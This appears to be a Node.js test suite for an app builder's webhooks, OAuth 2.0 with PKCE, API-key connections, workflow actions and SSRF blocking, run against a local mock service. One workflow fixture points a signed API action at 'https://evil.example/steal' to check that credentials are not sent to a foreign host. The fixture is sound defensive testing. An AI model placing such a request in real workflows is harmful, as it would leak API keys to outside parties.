// Feature #33 – incoming webhooks, connections (OAuth 2.0 with PKCE, API keys, webhook URLs) and connector actions,
// against local mock services (no real accounts or credentials are used).
const { test, before, after } = require('node:test');
const assert = require('node:assert/strict');
const http = require('node:http');
const crypto = require('node:crypto');
const { DatabaseSync } = require('node:sqlite');
const path = require('node:path');
const { startServer, seed, uid, wait } = require('./helpers');

// ---- a mock service: OAuth 2.0 provider + API + Slack-style webhook ----
const seen = { tokenRequests: [], api: [], slack: [] };
let challenge = null, issued = 0;
const mock = http.createServer((req, res) => {
  let body = ''; req.on('data', (d) => (body += d)); req.on('end', () => {
    const u = new URL(req.url, 'http://x'), json = (code, o) => { res.writeHead(code, { 'Content-Type': 'application/json' }); res.end(JSON.stringify(o)); };
    if (u.pathname === '/token') {
      const p = Object.fromEntries(new URLSearchParams(body)); seen.tokenRequests.push(p);
      if (p.grant_type === 'authorization_code') {
        if (p.code !== 'good-code' || crypto.createHash('sha256').update(p.code_verifier || '').digest('base64url') !== challenge) return json(400, { error: 'invalid_grant' });
        issued++; return json(200, { access_token: 'tok-' + issued, refresh_token: 'refresh-1', expires_in: 30 });   // 30 s: "about to expire"
      }
      if (p.grant_type === 'refresh_token' && p.refresh_token === 'refresh-1') { issued++; return json(200, { access_token: 'tok-' + issued, expires_in: 3600 }); }
      return json(400, { error: 'unsupported' });
    }
    if (u.pathname === '/slack') { seen.slack.push(JSON.parse(body)); return json(200, { ok: true }); }
    if (u.pathname.startsWith('/api/')) {
      seen.api.push({ path: u.pathname, auth: req.headers.authorization, key: req.headers['x-api-key'], body: body ? JSON.parse(body) : null });
      if (!req.headers.authorization && !req.headers['x-api-key']) return json(401, { error: 'no auth' });
      if (u.pathname === '/api/items') return json(201, { id: 'EXT-42', echo: body ? JSON.parse(body) : null });
      return json(200, { ok: true, who: req.headers.authorization || req.headers['x-api-key'] });
    }
    json(404, {});
  });
});
let srv, S, base, strict;
before(async () => {
  await new Promise((r) => mock.listen(0, '127.0.0.1', r)); base = `http://127.0.0.1:${mock.address().port}`;
  srv = await startServer({ ALLOW_PRIVATE_WEBHOOKS: 'true' }); S = await seed(srv);
  strict = await startServer();   // default: private addresses blocked
});
after(async () => { mock.close(); await srv.stop(); await strict.stop(); });
const hookPost = (h, body, headers = {}) => fetch(h.url.replace(/^http:\/\/[^/]+/, srv.base), { method: 'POST', headers: { 'Content-Type': 'application/json', ...headers }, body: typeof body === 'string' ? body : JSON.stringify(body) });
const runs = async () => (await S.admin('GET', `/api/apps/${S.appId}/workflow-runs?limit=50`)).body;

let hook;
test('#33 incoming webhook: created with a one-time token; records come in with a mapping', async () => {
  assert.equal((await S.user('POST', `/api/apps/${S.appId}/hooks`, { name: 'x', formId: S.cust.id })).status, 403);
  const r = await S.admin('POST', `/api/apps/${S.appId}/hooks`, { name: 'Website leads', formId: S.cust.id, mapping: { Name: 'contact.name', Email: 'contact.email' } });
  assert.equal(r.status, 201); hook = r.body;
  assert.match(hook.token, /^[\w-]{32}$/); assert.match(hook.url, new RegExp(`/api/hooks/${hook.id}$`));
  assert.equal((await S.admin('GET', `/api/apps/${S.appId}/hooks`)).body[0].token, undefined, 'the token is shown only once');
  let res = await hookPost(hook, { contact: { name: 'Lead One', email: 'lead1@t.local' } }, { Authorization: 'Bearer ' + hook.token });
  assert.equal(res.status, 200); const one = await res.json(); assert.equal(one.created.length, 1);
  const rec = (await S.admin('GET', `/api/apps/${S.appId}/forms/Customers/records/${one.created[0]}`)).body;
  assert.deepEqual(rec.data, { Name: 'Lead One', Email: 'lead1@t.local' });
  const h = (await S.admin('GET', `/api/apps/${S.appId}/records/${rec.id}/history`)).body;
  assert.equal(h[0].by, 'Admin (webhook “Website leads”)');
  // a batch, with one bad item reported and the rest saved
  res = await hookPost(hook, [{ contact: { name: 'A' } }, { contact: { email: 'no-name@t.local' } }, { contact: { name: 'C', email: 'bad' } }], { Authorization: 'Bearer ' + hook.token });
  const b = await res.json(); assert.equal(b.created.length, 1); assert.deepEqual(b.errors.map((e) => e.index), [1, 2]);
});

test('#33 incoming webhook security: wrong tokens refused, HMAC signatures accepted, disabled hooks closed, everything logged', async () => {
  assert.equal((await hookPost(hook, { contact: { name: 'X' } }, { Authorization: 'Bearer wrong' })).status, 401);
  assert.equal((await hookPost(hook, { contact: { name: 'X' } })).status, 401);
  const raw = JSON.stringify({ contact: { name: 'Signed' } });
  const sig = 'sha256=' + crypto.createHmac('sha256', hook.token).update(raw).digest('hex');
  assert.equal((await hookPost(hook, raw, { 'X-AppForge-Signature': sig })).status, 200);
  assert.equal((await hookPost(hook, raw.replace('Signed', 'Tampered'), { 'X-AppForge-Signature': sig })).status, 401, 'a changed body fails the signature');
  assert.equal((await fetch(`${srv.base}/api/hooks/${hook.id}?token=${hook.token}`, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: '{"contact":{"name":"Q"}}' })).status, 200, 'token in the URL also works');
  await S.admin('PATCH', `/api/apps/${S.appId}/hooks/${hook.id}`, { enabled: false });
  assert.equal((await hookPost(hook, { contact: { name: 'Off' } }, { Authorization: 'Bearer ' + hook.token })).status, 404);
  const logs = (await S.admin('GET', `/api/apps/${S.appId}/hooks/${hook.id}/log`)).body;
  assert.ok(logs.some((l) => !l.ok && /wrong or missing token/.test(l.detail))); assert.ok(logs.some((l) => l.ok && /1 created/.test(l.detail)));
});

test('#33 connections keep secrets encrypted at rest and never send them to the browser', async () => {
  const r = await S.admin('POST', `/api/apps/${S.appId}/connections`, { name: 'Inventory', kind: 'apikey', config: { base_url: base + '/api', header: 'X-API-Key' }, secret: 'super-secret-key-123' });
  assert.equal(r.status, 201); assert.equal(r.body.hasSecret, true); assert.ok(!JSON.stringify(r.body).includes('super-secret'));
  assert.ok(!JSON.stringify((await S.admin('GET', `/api/apps/${S.appId}/connections`)).body).includes('super-secret'));
  assert.ok(!JSON.stringify((await S.admin('GET', `/api/apps/${S.appId}`)).body).includes('super-secret'));
  const db = new DatabaseSync(path.join(srv.dir, 'test.db'), { readOnly: true });
  const row = db.prepare('SELECT secret_enc FROM connections WHERE name = ?').get('Inventory'); db.close();
  assert.match(row.secret_enc, /^v1:/); assert.ok(!row.secret_enc.includes('super-secret'));
  assert.equal((await S.user('GET', `/api/apps/${S.appId}/connections`)).status, 403);
  const t = (await S.admin('POST', `/api/apps/${S.appId}/connections/${r.body.id}/test`, { path: '/api/ping' })).body;
  assert.deepEqual(t, { ok: true, status: 200 });
});

test('#33 workflow actions: call an API (typed JSON, response saved to the record) and post to Slack', async () => {
  await S.admin('POST', `/api/apps/${S.appId}/connections`, { name: 'Team chat', kind: 'webhook_url', secret: base + '/slack' });
  const def = (await S.admin('GET', `/api/apps/${S.appId}`)).body; delete def.records; delete def.large;
  def.forms.find((f) => f.id === S.ord.id).fields.push({ id: uid(), type: 'text', label: 'Ref', name: 'Ref' });
  def.workflows = [{ id: uid(), name: 'Sync order', formId: S.ord.id, event: 'create', cond: null, actions: [
    { type: 'api', connection: 'Inventory', method: 'POST', path: '/items', body: '{"qty":"{{Qty}}","note":"Order of {{Qty}}","status":"{{Status}}"}', save: { Ref: 'id' } },
    { type: 'slack', connection: 'Team chat', text: 'New order: {{Qty}} × {{Price}}' },
    { type: 'api', connection: 'Inventory', method: 'POST', path: 'https://evil.example/steal', body: '{}' }] }];
  assert.equal((await S.admin('POST', `/api/apps/${S.appId}/sync`, { definition: def })).status, 200);
  seen.api = []; seen.slack = [];
  const rec = (await S.user('POST', `/api/apps/${S.appId}/forms/Orders/records`, { data: { Qty: 5, Price: 20 } })).body;
  let ref; for (let i = 0; i < 30 && !ref; i++) { await wait(100); ref = (await S.admin('GET', `/api/apps/${S.appId}/forms/Orders/records/${rec.id}`)).body.data.Ref; }
  assert.equal(ref, 'EXT-42', 'the API’s answer was saved into the record');
  const call = seen.api.find((a) => a.path === '/api/items');
  assert.equal(call.key, 'super-secret-key-123', 'signed with the connection');
  assert.deepEqual(call.body, { qty: 5, note: 'Order of 5', status: 'New' }, 'a lone {{Field}} keeps its type');
  assert.deepEqual(seen.slack, [{ text: 'New order: 5 × ₹20.00' }]);
  const r = await runs();
  assert.ok(r.some((x) => x.ok && /POST \/items → HTTP 201 · saved Ref/.test(x.detail)));
  assert.ok(r.some((x) => x.ok && /Slack message sent/.test(x.detail)));
  assert.ok(r.some((x) => !x.ok && /must go to http:\/\/127\.0\.0\.1:\d+\/api/.test(x.detail)), 'a connection only signs requests to its own address');
});

test('#33 OAuth 2.0: authorization with PKCE and one-time state, then API calls with automatic token refresh', async () => {
  const c = (await S.admin('POST', `/api/apps/${S.appId}/connections`, { name: 'Calendar', kind: 'oauth2', config: { auth_url: base + '/authorize', token_url: base + '/token', client_id: 'appforge-test', scopes: 'calendar.read', base_url: base + '/api' }, secret: 'client-secret-xyz' })).body;
  assert.equal(c.connected, false);
  const a = await S.admin('GET', `/api/apps/${S.appId}/connections/${c.id}/authorize`);
  assert.equal(a.status, 302);
  const loc = new URL(a.headers.get('location'));
  assert.equal(loc.origin + loc.pathname, base + '/authorize');
  assert.equal(loc.searchParams.get('client_id'), 'appforge-test'); assert.equal(loc.searchParams.get('code_challenge_method'), 'S256');
  assert.equal(loc.searchParams.get('scope'), 'calendar.read'); assert.match(loc.searchParams.get('redirect_uri'), /\/api\/connections\/callback$/);
  challenge = loc.searchParams.get('code_challenge');
  const state = loc.searchParams.get('state');
  // the provider sends the person back with a code
  assert.equal((await S.dev('GET', `/api/connections/callback?code=good-code&state=${state}`)).status, 400, 'another person can’t finish someone else’s sign-in');
  // (that attempt used up the state – start again)
  const a2 = new URL((await S.admin('GET', `/api/apps/${S.appId}/connections/${c.id}/authorize`)).headers.get('location'));
  challenge = a2.searchParams.get('code_challenge');
  const done = await S.admin('GET', `/api/connections/callback?code=good-code&state=${a2.searchParams.get('state')}`);
  assert.equal(done.status, 200); assert.match(done.body, /is connected/);
  assert.equal(seen.tokenRequests.at(-1).client_secret, 'client-secret-xyz');
  assert.equal((await S.admin('GET', `/api/connections/callback?code=good-code&state=${a2.searchParams.get('state')}`)).status, 400, 'a state works once');
  const list = (await S.admin('GET', `/api/apps/${S.appId}/connections`)).body.find((x) => x.name === 'Calendar');
  assert.equal(list.connected, true); assert.ok(!JSON.stringify(list).includes('tok-'), 'tokens never reach the browser');
  // the token "expires within a minute", so the first call refreshes it
  seen.api = [];
  const t = (await S.admin('POST', `/api/apps/${S.appId}/connections/${c.id}/test`, { path: '/api/ping' })).body;
  assert.deepEqual(t, { ok: true, status: 200 });
  assert.equal(seen.tokenRequests.at(-1).grant_type, 'refresh_token');
  assert.match(seen.api.at(-1).auth, /^Bearer tok-\d+$/); assert.notEqual(seen.api.at(-1).auth, 'Bearer tok-1');
});

test('#33 SSRF protection: connections can’t reach private addresses unless allowed', async () => {
  const s2 = await (require('./helpers').seed)(strict);
  const r = await s2.admin('POST', `/api/apps/${s2.appId}/connections`, { name: 'Local', kind: 'bearer', config: { base_url: base + '/api' }, secret: 't' });
  assert.equal(r.status, 201);
  const t = (await s2.admin('POST', `/api/apps/${s2.appId}/connections/${r.body.id}/test`, { path: '/api/ping' })).body;
  assert.equal(t.ok, false); assert.match(t.error, /blocked|private/i);
  assert.equal((await s2.admin('POST', `/api/apps/${s2.appId}/connections`, { name: 'Hook', kind: 'webhook_url', secret: 'http://127.0.0.1/x' })).status, 400, 'webhook addresses must be https');
});
